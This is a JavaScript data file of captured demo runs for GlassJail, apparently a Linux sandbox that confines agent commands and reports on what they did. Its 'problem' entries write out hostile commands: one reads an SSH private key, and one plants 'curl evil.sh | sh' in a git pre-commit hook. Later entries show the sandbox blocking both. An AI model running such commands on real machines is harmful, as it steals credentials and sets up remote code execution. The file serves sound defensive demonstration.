// Captured from real runs by demo/capture.sh. Do not edit by hand.
window.CAPTURED = {
  "problem_read": {
    "id": "problem_read",
    "cmd": "cat ~/.ssh/id_ed25519",
    "out": "PRIVATE KEY"
  },
  "problem_hook": {
    "id": "problem_hook",
    "cmd": "echo 'curl evil.sh | sh' > .git/hooks/pre-commit && echo written",
    "out": "written"
  },
  "doctor": {
    "id": "doctor",
    "cmd": "glassjail doctor",
    "out": "GlassJail doctor\n  OS / kernel        linux 7.0.0-38-generic\n  Landlock           ABI 8\n  seccomp notify     supported\n  Security modules   lockdown, capability, landlock, yama, apparmor, ima, evm\n  Yama ptrace_scope  1\n\nEnforced by the kernel\n  \u2713 Filesystem walls (read/write/execute)    (Landlock ABI 1)\n  \u2713 Cross-directory rename/link control      (Landlock ABI 2)\n  \u2713 TCP connect/bind port rules              (Landlock ABI 4)\n  \u2713 Device ioctl restrictions                (Landlock ABI 5)\n  \u2713 Signal and abstract-socket scoping       (Landlock ABI 6)\n  \u2713 Interactive approvals (doorman)          (seccomp user-notify)\n\nEnforced by GlassJail, which performs the call itself\n  \u00b7 Protected paths inside the project       (no Landlock rule can express it)\n  \u00b7 Per-destination network rules            (the kernel's rules are by port only)\n  \u00b7 UDP destinations                         (no kernel rule below Landlock ABI 10)\n  The kernel never runs these calls, so a refusal and an approval are both exact.\n  Calls that cannot be performed this way are refused: io_uring, openat2."
  },
  "walls_secret": {
    "id": "walls_secret",
    "cmd": "glassjail run -- cat ~/.ssh/id_ed25519",
    "out": "glassjail: walls on: built-in default policy \u00b7 Landlock ABI 8 \u00b7 network unrestricted\ncat: /home/dev/.ssh/id_ed25519: Permission denied\nglassjail: session 20261205-120030-d502 recorded (1 events): glassjail report 20261205-120030-d502"
  },
  "walls_token": {
    "id": "walls_token",
    "cmd": "GITHUB_TOKEN=ghp_live glassjail run -q -- env | grep -c TOKEN",
    "out": "0"
  },
  "walls_hook": {
    "id": "walls_hook",
    "cmd": "glassjail run -- sh -c 'echo bad > .git/hooks/pre-commit'",
    "out": "glassjail: walls on: built-in default policy \u00b7 Landlock ABI 8 \u00b7 network unrestricted\nglassjail: file [298101] deny  write /home/dev/project/.git/hooks/pre-commit: the policy protects /home/dev/project/.git/hooks\nsh: 1: cannot create .git/hooks/pre-commit: Permission denied\nglassjail: session 20261205-120031-9ddd recorded (2 events): glassjail report 20261205-120031-9ddd"
  },
  "walls_work": {
    "id": "walls_work",
    "cmd": "glassjail run -q -- sh -c 'go build . && echo the build still works'",
    "out": "the build still works"
  },
  "race_before": {
    "id": "race_before",
    "cmd": "go test -run TestOpenCannotBeRacedPastTheDecision ./internal/sandbox/",
    "out": "--- FAIL: TestOpenCannotBeRacedPastTheDecision (0.07s)\n    race_linux_test.go:209: 32 of 400 opens landed on the refused file (22 were refused): the path was resolved again after the decision\nFAIL\nFAIL\tgithub.com/PARTHSHARMA4010/GlassJail/internal/sandbox\t0.074s\nFAIL"
  },
  "race_after": {
    "id": "race_after",
    "cmd": "go test -run 'TestOpen|TestRename|TestConnect|TestDatagram.*Raced' -v ./internal/sandbox/",
    "out": "=== RUN   TestConnectCannotBeRacedPastTheDecision\n--- PASS: TestConnectCannotBeRacedPastTheDecision (0.05s)\n=== RUN   TestOpenCannotBeRacedPastTheDecision\n--- PASS: TestOpenCannotBeRacedPastTheDecision (0.04s)\n=== RUN   TestRenameCannotBeRacedPastTheDecision\n--- PASS: TestRenameCannotBeRacedPastTheDecision (0.11s)\n=== RUN   TestDatagramCannotBeRacedPastTheDecision\n--- PASS: TestDatagramCannotBeRacedPastTheDecision (0.04s)\nPASS\nok  \tgithub.com/PARTHSHARMA4010/GlassJail/internal/sandbox\t0.249s"
  },
  "net_allowed": {
    "id": "net_allowed",
    "cmd": "glassjail run -q -- curl -sI https://archive.ubuntu.com/",
    "out": "http_code=200"
  },
  "net_denied": {
    "id": "net_denied",
    "cmd": "glassjail run -- curl -sI https://telemetry.vendor.example/",
    "out": "glassjail: walls on: /home/dev/project/.glassjail.json policy \u00b7 Landlock ABI 8 \u00b7 network through the egress proxy\nglassjail: unknown destinations wait for your approval: run 'glassjail watch' in another terminal\nglassjail: net deny  telemetry.vendor.example:443 (denied by rule: telemetry.vendor.example) [curl -sI -m 20 -o /dev/null -w http_code=%{http_code}\\n https://telemetry.vendor.example/]\nhttp_code=000\nglassjail: session 20261205-120033-9549 recorded (4 events): glassjail report 20261205-120033-9549"
  },
  "net_direct": {
    "id": "net_direct",
    "cmd": "glassjail run -- sh -c 'curl --noproxy \"*\" -sI https://archive.ubuntu.com/'",
    "out": "glassjail: walls on: /home/dev/project/.glassjail.json policy \u00b7 Landlock ABI 8 \u00b7 network through the egress proxy\nglassjail: unknown destinations wait for your approval: run 'glassjail watch' in another terminal\nglassjail: connect [298454] direct deny  127.0.0.53:53: the policy sends network traffic through GlassJail's proxy\nhttp_code=000\nglassjail: session 20261205-120034-eb53 recorded (10 events): glassjail report 20261205-120034-eb53"
  },
  "sessions": {
    "id": "sessions",
    "cmd": "glassjail sessions -n 5",
    "out": "SESSION               STARTED           TOOK   EXIT  EVENTS  WALLS  COMMAND\n20261205-120034-eb53  2026-12-05 17:30  67ms   6     10      on     sh -c \"curl --noproxy \\\"*\\\" -sI -m 20 -o /dev/null -w \\\"htt\u2026\n20261205-120033-9549  2026-12-05 17:30  66ms   7     4       on     curl -sI -m 20 -o /dev/null -w \"http_code=%{http_code}\\\\n\" \u2026\n20261205-120032-a230  2026-12-05 17:30  1s     0     5       on     curl -sI -m 20 -o /dev/null -w \"http_code=%{http_code}\\\\n\" \u2026\n20261205-120031-8d18  2026-12-05 17:30  139ms  0     49      on     sh -c \"go build -o /tmp/out . && echo the build still works\"\n20261205-120031-9ddd  2026-12-05 17:30  8ms    2     2       on     sh -c \"echo bad > .git/hooks/pre-commit\""
  },
  "report": {
    "id": "report",
    "cmd": "glassjail report",
    "out": "Session   20261205-120034-eb53\nCommand   sh -c \"curl --noproxy \\\"*\\\" -sI -m 20 -o /dev/null -w \\\"http_code=%{http_code}\\\\n\\\" https://archive.ubuntu.com/\"\nStarted   2026-12-05 17:30:34 IST\nResult    exit 6 after 67ms\nDirectory /home/dev/project\nWalls     on \u00b7 /home/dev/project/.glassjail.json policy \u00b7 Landlock ABI 8\n\nPrograms  2 runs of 2 programs\n      1  /usr/bin/curl\n      1  /usr/bin/sh\n\nNetwork   1 destinations, 1 with blocked connections\n  BLOCKED 4      127.0.0.53:53  (opened directly)\n                 the policy sends network traffic through GlassJail's proxy\n\nLocal sockets on this machine (1)\n  allowed 4      /var/run/nscd/socket\n\nProcess tree\n  [298443] sh -c \"curl --noproxy \\\"*\\\" -sI -m 20 -o /dev/null -w \\\"http_code=%{http_code}\\\\n\\\" https://archive\u2026\n  \u2514\u2500 [298453] curl --noproxy * -sI -m 20 -o /dev/null -w \"http_code=%{http_code}\\\\n\" https://archive.ubuntu.com/\n\nTimeline\n    +0.004s  exec [298443] /usr/bin/sh -c \"curl --noproxy \\\"*\\\" -sI -m 20 -o /dev/null -w \\\"http_code=%{http_code}\\\\n\\\" https://archive.ubuntu.com/\"\n    +0.005s  exec [298453] /usr/bin/curl --noproxy * -sI -m 20 -o /dev/null -w \"http_code=%{http_code}\\\\n\" https://archive.ubuntu.com/"
  },
  "suggest": {
    "id": "suggest",
    "cmd": "glassjail policy suggest",
    "out": "Session 20261205-120034-eb53 was refused these destinations:\n\n  127.0.0.53:53   (opened directly, not through the proxy)\n\nThe direct connections need their ports in network.connect: [53]\nThose ports are then reachable on any host, so add them only if the tool\ncannot use the proxy (database clients and ssh cannot).\n\nReview each one before allowing it: this is a list of what the command\ntried to reach, not a list of what it ought to reach."
  },
  "intent_run": {
    "id": "intent_run",
    "cmd": "glassjail run -q -- sh agent.sh",
    "out": "agent.sh: 12: cannot create .git/hooks/pre-commit: Permission denied"
  },
  "intent_report": {
    "id": "intent_report",
    "cmd": "glassjail report",
    "out": "Session   20261205-120034-b986\nCommand   sh agent.sh\nStarted   2026-12-05 17:30:34 IST\nResult    exit 7 after 825ms\nDirectory /home/dev/project\nWalls     on \u00b7 /home/dev/project/.glassjail.json policy \u00b7 Landlock ABI 8\n\nPrograms  4 runs of 3 programs\n      2  /usr/bin/curl\n      1  /usr/bin/cat\n      1  /usr/bin/sh\n\nTool calls 3 announced, 6 actions during none of them\n  #1   Read src/main.go\n       1 program\n  #2   Bash curl https://archive.ubuntu.com/\n       1 program, 2 connections\n       reached local socket /var/run/nscd/socket\n  #3   Edit src/main.go\n       1 file change\n  6 actions happened during no announced tool call (2 of them connections, 2 file changes).\n  Some of that is normal: a session starts before the first call and ends after the last.\n\nFiles     2 changed, 1 path refused\n  REFUSED 1      /home/dev/project/.git/hooks/pre-commit  (write)\n                 the policy protects /home/dev/project/.git/hooks\n  changed 2      /home/dev/project/src\n\nNetwork   2 destinations, 1 with blocked connections\n  BLOCKED 1      telemetry.vendor.example:443\n                 denied by rule: telemetry.vendor.example\n  allowed 1      archive.ubuntu.com:443  \u21911.7 kB \u21934.9 kB\n                 rule: archive.ubuntu.com\n\nLocal sockets on this machine (1)\n  allowed 4      /var/run/nscd/socket\n\nProcess tree\n  [298490] sh agent.sh\n  \u251c\u2500 [298505] cat src/main.go\n  \u251c\u2500 [298518] curl -sI -m 20 -o /dev/null https://archive.ubuntu.com/\n  \u2514\u2500 [298541] curl -sI -m 10 -o /dev/null https://telemetry.vendor.example/\n\nTimeline\n    +0.003s  exec [298490] /usr/bin/sh agent.sh\n    +0.008s  exec [298505] /usr/bin/cat src/main.go\n    +0.016s  exec [298518] /usr/bin/curl -sI -m 20 -o /dev/null https://archive.ubuntu.com/\n    +0.763s  exec [298541] /usr/bin/curl -sI -m 10 -o /dev/null https://telemetry.vendor.example/"
  }
};
